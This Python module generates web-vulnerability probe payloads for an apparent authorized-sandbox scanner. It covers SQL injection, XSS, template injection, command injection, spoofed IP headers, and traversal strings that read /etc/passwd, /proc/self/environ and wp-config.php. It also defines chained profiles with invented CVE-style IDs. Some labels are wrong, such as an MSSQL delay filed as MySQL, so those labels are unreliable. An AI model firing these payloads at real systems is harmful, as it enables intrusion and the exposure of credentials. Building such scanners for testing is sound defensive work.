"""CVE payload generator module.

Provides payload generators for various CVE types that integrate with
the AtlasSecOps lab probe framework. Each generator produces a dict of
parameter modifications suitable for use with probe_input() or probe_ip().

All payloads are designed for authorized sandbox environments only.
Never use against production or unauthorized targets.
"""

from __future__ import annotations

import re
from typing import Any, Dict, List, Optional, Tuple

# Sentinel values for IP spoofing detection
SENTINEL_203 = "203.0.113."
SENTINEL_198 = "198.51.100."

# SQL injection payload templates
SQL_PAYLOADS = {
    "error_based_single": "'",
    "error_based_numeric": "1;--",
    "boolean_blind_numeric_and": "1 AND 1=1",
    "boolean_blind_numeric_and_not": "1 AND 1=2",
    "boolean_blind_string_and": "' AND '1'='1",
    "boolean_blind_string_and_not": "' AND '1'='2'",
    "time_based_mysql": "1;WAITFOR DELAY '0:0:2'--",
    "time_based_postgres": "1;SELECT PG_SLEEP(2)--",
    "time_based_mysql2": "' OR SLEEP(2)--",
    "time_based_postgres2": "' OR PG_SLEEP(2)--",
}

# XSS payload templates
XSS_PAYLOADS = {
    "reflected_html": "<svg/onload=atlasxss9359()>",
    "reflected_json": "\"<svg/onload=atlasxss9359()>\"",
    "reflected_plain": "<script>alert(1)</script>",
    "dom_based": "onfocus=atlasxss9359()",
}

# SSTI payload templates
SSTI_PAYLOADS = {
    "java_template": "{{7*7}}",
    "d_template": "${7*7}",
    "e_template": "<%=7*7%>",
    "combined": "{{1337*7}}${1337*7}<%= 1337*7 %>",
}

# LFI payload templates
LFI_PAYLOADS = {
    "passwd_traversal": "../../../../../../../../etc/passwd",
    "etc_traversal": "../../../etc/passwd",
    "proc_traversal": "../../../../proc/self/environ",
}

# Command injection payload templates
CMDI_PAYLOADS = {
    "basic_marker": ";echo atlasCmd9359;",
    "basic_sleep": ";sleep 2;",
    "payload_with_marker": ";id;",
    "payload_with_sleep": ";sleep 2;",
}

# Path traversal for various CMS/frameworks
PATH_PAYLOADS_BY_SYSTEM = {
    "generic": "../../../../../../../../etc/passwd",
    "wordpress": "../wp-config.php",
    "django": "../../../../../../etc/passwd",
    "generic_file_read": "..%2f..%2f..%2fetc%2fpasswd",
}


class PayloadGenerator:
    """生成各类 CVE 漏洞利用payload的类。

    每个生成器都产出适合用于probe_input()或probe_ip()的参数修改字典。
    所有payload均仅供授权沙箱环境使用。绝不得用于生产或未授权目标。
    """

    @staticmethod
    def sql(payload_type: str = "error_based_single", param_value: str = "") -> Dict[str, str]:
        """生成SQL注入payload。

        Args:
            payload_type: payload类型，参见 SQL_PAYLOADS 键名
            param_value: 可选的参数值前缀/后缀

        Returns:
            可用于_set_value的修改后参数值
        """
        base = SQL_PAYLOADS.get(payload_type, SQL_PAYLOADS["error_based_single"])
        if param_value and not base.startswith(("'", "\"")):
            base = param_value + base
        return {"value": base, "type": "sqli", "category": payload_type}

    @staticmethod
    def sqli_error_single(param_value: str = "") -> Dict[str, str]:
        """单引号错误型SQL注入"""
        return PayloadGenerator.sql("error_based_single", param_value)

    @staticmethod
    def sqli_boolean_and(param_value: str = "") -> Dict[str, str]:
        """布尔盲注AND 1=1/1=2"""
        return PayloadGenerator.sql("boolean_blind_numeric_and", param_value)

    @staticmethod
    def sqli_time_mysql(param_value: str = "") -> Dict[str, str]:
        """MySQL时间盲注"""
        return PayloadGenerator.sql("time_based_mysql", param_value)

    @staticmethod
    def xss_reflected(html: bool = True, json_escape: bool = False) -> Dict[str, str]:
        """生成反射型XSSpayload。

        Args:
            html: 是否生成HTML上下文payload
            json_escape: 是否JSON escape the payload

        Returns:
            包含payload和上下文类型的字典
        """
        if json_escape:
            payload = "<svg/onload=atlasxss9359()>"
            return {"value": payload, "type": "xss", "context": "json", "encoding": "escaped"}

        if html:
            payload = "<svg/onload=atlasxss9359()>"
            return {"value": payload, "type": "xss", "context": "html"}

        payload = "\"<svg/onload=atlasxss9359()>\""
        return {"value": payload, "type": "xss", "context": "json"}

    @staticmethod
    def ssti(template_type: str = "combined") -> Dict[str, str]:
        """生成模板注入payload。

        Args:
            template_type: 模板类型，参见 SSTI_PAYLOADS 键名

        Returns:
            包含payload的字典
        """
        base = SSTI_PAYLOADS.get(template_type, SSTI_PAYLOADS["combined"])
        return {"value": base, "type": "ssti", "template": template_type}

    @staticmethod
    def lfi(traversal_type: str = "generic") -> Dict[str, str]:
        """生成路径遍历/LFIpayload。

        Args:
            traversal_type: traversal类型，参见 PATH_PAYLOADS_BY_SYSTEM 键名

        Returns:
            包含payload的字典
        """
        base = PATH_PAYLOADS_BY_SYSTEM.get(traversal_type, PATH_PAYLOADS_BY_SYSTEM["generic"])
        return {"value": base, "type": "lfi", "system": traversal_type}

    @staticmethod
    def cmdi(marker: bool = True, sleep: bool = False) -> Dict[str, str]:
        """生成命令注入payload。

        Args:
            marker: 是否包含atlasCmd9359标记
            sleep: 是否包含sleep 2延迟

        Returns:
            包含payload的字典
        """
        parts = []
        if marker:
            parts.append(";echo atlasCmd9359")
        if sleep:
            parts.append(";sleep 2")
        if not parts:
            parts.append(";echo test")

        payload = "".join(parts) + ";"
        return {"value": payload, "type": "cmdi", "marker": marker, "sleep": sleep}

    # Backwards-compatible alias (previous releases shipped a misspelled name).
    cmpi = cmdi

    @staticmethod
    def ip_spoof(header_name: str, sentinel: str = SENTINEL_203) -> Dict[str, str]:
        """生成IP伪造header值。

        Args:
            header_name: header名称（xff, x-real-ip, cf-connecting-ip等）
            sentinel: 哨兵地址，默认为203.0.113.x格式

        Returns:
            包含伪造IP值的字典
        """
        template_map = {
            "xff": "{ip}",
            "x-real-ip": "{ip}",
            "cf-connecting-ip": "{ip}",
            "cf-connection-ip": "{ip}",
            "true-client-ip": "{ip}",
            "x-client-ip": "{ip}",
            "client-ip": "{ip}",
            "forwarded": "for={ip}",
            "x-originating-ip": "{ip}",
            "x-cluster-client-ip": "{ip}",
            "fastly-client-ip": "{ip}",
            "eo-connecting-ip": "{ip}",
            "x-azure-clientip": "{ip}",
            "x-forwarded": "{ip}",
            "forwarded-for": "{ip}",
        }
        template = template_map.get(header_name, "{ip}")
        ip_value = template.format(ip=sentinel)
        return {"value": ip_value, "type": "ip_spoof", "header": header_name}

    @staticmethod
    def uri_ip_param(param_name: str = "ip", sentinel: str = SENTINEL_203) -> Dict[str, str]:
        """生成URI IP参数值。

        Args:
            param_name: 参数名称
            sentinel: 哨兵地址

        Returns:
            包含URI参数值的字典
        """
        return {"value": sentinel, "type": "uri_ip", "param": param_name}

    @staticmethod
    def cms_traversal(cms: str = "generic", file_target: str = "passwd") -> Dict[str, str]:
        """生成CMS特定的路径遍历payload。

        Args:
            cms: CMS类型（wordpress, django, generic）
            file_target: 目标文件（passwd, config, etc）

        Returns:
            包含traversal payload的字典
        """
        bases = {
            "wordpress": "../wp-config.php",
            "django": "../../../../../../etc/passwd",
            "generic": "../../../../../../../../etc/passwd",
            "joomla": "../../../../administrator/components/com_config/config.xml",
        }
        base = bases.get(cms, bases["generic"])
        return {"value": base, "type": "lfi", "cms": cms, "target": file_target}


# 预定义的CVE组合探测配置
CVE_PROFILES = {
    "cve_2023_0001": {
        "name": "SQL注入 + IP伪造组合",
        "description": "结合SQL错误注入与XFF头探测，验证在携带伪造来源头后是否仍可注入",
        "steps": [
            {"type": "sqli", "variant": "error_based_single", "parameter": "id"},
            {"type": "ip_spoof", "header": "xff", "sentinel": "203.0.113.10"},
        ],
        "expected_outcomes": {
            "sqli": "risk",
            "ip_spoof": "risk",
        },
    },
    "cve_2021_0002": {
        "name": "XSS + CDN Host 探测",
        "description": "结合反射型XSS与CDN节点Host头探测",
        "steps": [
            {"type": "xss", "variant": "reflected_html", "parameter": "q", "context": "html"},
            {"type": "cdn_host", "host": "cdn.example.net"},
        ],
        "expected_outcomes": {
            "xss": "risk",
            "cdn_host": "risk",
        },
    },
    "cve_2020_0003": {
        "name": "SSTI + SQL注入组合",
        "description": "先通过SSTI探测入口，再进行SQL注入检测",
        "steps": [
            {"type": "ssti", "template": "combined", "parameter": "template"},
            {"type": "sqli", "variant": "boolean_blind_numeric_and", "parameter": "id"},
        ],
        "expected_outcomes": {
            "ssti": "risk",
            "sqli": "risk",
        },
    },
    "cve_2022_0001": {
        "name": "XSS + SQL注入组合链",
        "description": "反射型XSS与布尔盲注SQL注入的组合检测",
        "steps": [
            {"type": "xss", "variant": "reflected_html", "parameter": "q"},
            {"type": "sqli", "variant": "boolean_blind_numeric_and", "parameter": "id"},
        ],
        "expected_outcomes": {
            "xss": "risk",
            "sqli": "risk",
        },
    },
    "cve_2021_0003": {
        "name": "SSTI + LFI 组合链",
        "description": "模板注入与路径遍历的组合检测",
        "steps": [
            {"type": "ssti", "template": "combined", "parameter": "template"},
            {"type": "lfi", "traversal": "generic", "parameter": "file"},
        ],
        "expected_outcomes": {
            "ssti": "risk",
            "lfi": "risk",
        },
    },
    "cve_2020_0004": {
        "name": "IP伪造 + CMDI 组合链",
        "description": "IP伪造与命令注入的组合检测",
        "steps": [
            {"type": "ip_spoof", "header": "xff", "sentinel": "203.0.113.10"},
            {"type": "cmdi", "marker": True, "sleep": True, "parameter": "cmd"},
        ],
        "expected_outcomes": {
            "ip_spoof": "risk",
            "cmdi": "risk",
        },
    },
    "cve_2019_0005": {
        "name": "LFI → 配置泄露 → 命令注入",
        "description": "先路径遍历读取配置，再借助泄露信息尝试命令注入的组合链",
        "steps": [
            {"type": "lfi", "traversal": "passwd_traversal", "parameter": "file"},
            {"type": "cmdi", "marker": True, "sleep": False, "parameter": "cmd"},
        ],
        "expected_outcomes": {"lfi": "risk", "cmdi": "risk"},
    },
    "cve_2018_0006": {
        "name": "SQL注入 → SSTI 组合链",
        "description": "布尔盲注确认注入入口后，叠加模板注入的组合检测",
        "steps": [
            {"type": "sqli", "variant": "boolean_blind_numeric_and", "parameter": "id"},
            {"type": "ssti", "template": "combined", "parameter": "template"},
        ],
        "expected_outcomes": {"sqli": "risk", "ssti": "risk"},
    },
    "cve_2022_0007": {
        "name": "时间盲注 + 命令延迟组合链",
        "description": "SQL 时间盲注与命令注入时间延迟双重时序验证",
        "steps": [
            {"type": "sqli", "variant": "time_based_mysql", "parameter": "id"},
            {"type": "cmdi", "marker": False, "sleep": True, "parameter": "cmd"},
        ],
        "expected_outcomes": {"sqli": "risk", "cmdi": "risk"},
    },
    "cve_2023_0008": {
        "name": "XSS + SSTI + LFI 三段链",
        "description": "反射型 XSS、模板注入与路径遍历的三段组合可达性研判",
        "steps": [
            {"type": "xss", "variant": "reflected_html", "parameter": "q"},
            {"type": "ssti", "template": "combined", "parameter": "template"},
            {"type": "lfi", "traversal": "generic", "parameter": "file"},
        ],
        "expected_outcomes": {"xss": "risk", "ssti": "risk", "lfi": "risk"},
    },
    "cve_2021_0009": {
        "name": "CDN 节点 Host + XFF 伪造组合",
        "description": "CDN 节点 Host 绑定叠加 XFF 伪造，验证源站 IP 信任边界",
        "steps": [
            {"type": "cdn_host", "host": "cdn.example.net"},
            {"type": "ip_spoof", "header": "xff", "sentinel": "203.0.113.10"},
        ],
        "expected_outcomes": {"cdn_host": "risk", "ip_spoof": "risk"},
    },
}


def get_profile(profile_id: str) -> Optional[Dict[str, Any]]:
    """获取CVE配置文件。

    Args:
        profile_id: 配置文件ID，参见 CVE_PROFILES 键名

    Returns:
        配置字典，如果不存在则返回None
    """
    return CVE_PROFILES.get(profile_id)


def list_profiles() -> List[str]:
    """列出可用的CVE配置文件ID。"""
    return list(CVE_PROFILES.keys())


def generate_chain_payloads(profile_id: str) -> List[Dict[str, Any]]:
    """根据CVE配置文件生成payload链。

    Args:
        profile_id: 配置文件ID

    Returns:
        payload操作列表，每个操作包含type、value和应用位置元数据
    """
    profile = get_profile(profile_id)
    if not profile:
        return []

    results = []
    for step in profile.get("steps", []):
        step_type = step.get("type")
        parameter = step.get("parameter", "")

        if step_type == "sqli":
            variant = step.get("variant", "error_based_single")
            results.append({
                "type": "sqli",
                "parameter": parameter,
                "payload": PayloadGenerator.sql(variant),
                "metadata": {"cve": profile_id, "variant": variant},
            })
        elif step_type == "xss":
            variant = step.get("variant", "reflected_html")
            context = step.get("context", "html")
            results.append({
                "type": "xss",
                "parameter": parameter,
                "payload": PayloadGenerator.xss_reflected(html=(context == "html")),
                "metadata": {"cve": profile_id, "variant": variant, "context": context},
            })
        elif step_type == "ssti":
            template = step.get("template", "combined")
            results.append({
                "type": "ssti",
                "parameter": parameter,
                "payload": PayloadGenerator.ssti(template),
                "metadata": {"cve": profile_id, "template": template},
            })
        elif step_type == "lfi":
            traversal = step.get("traversal", "generic")
            results.append({
                "type": "lfi",
                "parameter": parameter,
                "payload": PayloadGenerator.lfi(traversal),
                "metadata": {"cve": profile_id, "traversal": traversal},
            })
        elif step_type == "cmdi":
            marker = step.get("marker", True)
            sleep = step.get("sleep", False)
            results.append({
                "type": "cmdi",
                "parameter": parameter,
                "payload": PayloadGenerator.cmdi(marker=marker, sleep=sleep),
                "metadata": {"cve": profile_id, "marker": marker, "sleep": sleep},
            })
        elif step_type == "ip_spoof":
            header = step.get("header", "xff")
            sentinel = step.get("sentinel", SENTINEL_203)
            results.append({
                "type": "ip_spoof",
                "header": header,
                "payload": PayloadGenerator.ip_spoof(header, sentinel),
                "metadata": {"cve": profile_id, "header": header, "sentinel": sentinel},
            })
        elif step_type == "uri_ip":
            param = step.get("param", "ip")
            sentinel = step.get("sentinel", SENTINEL_203)
            results.append({
                "type": "uri_ip",
                "parameter": param,
                "payload": PayloadGenerator.uri_ip_param(param, sentinel),
                "metadata": {"cve": profile_id, "param": param, "sentinel": sentinel},
            })
        elif step_type == "cdn_host":
            host = step.get("host", "")
            results.append({
                "type": "cdn_host",
                "host": host,
                "payload": None,  # 由框架自行处理Host头
                "metadata": {"cve": profile_id, "host": host},
            })

    return results

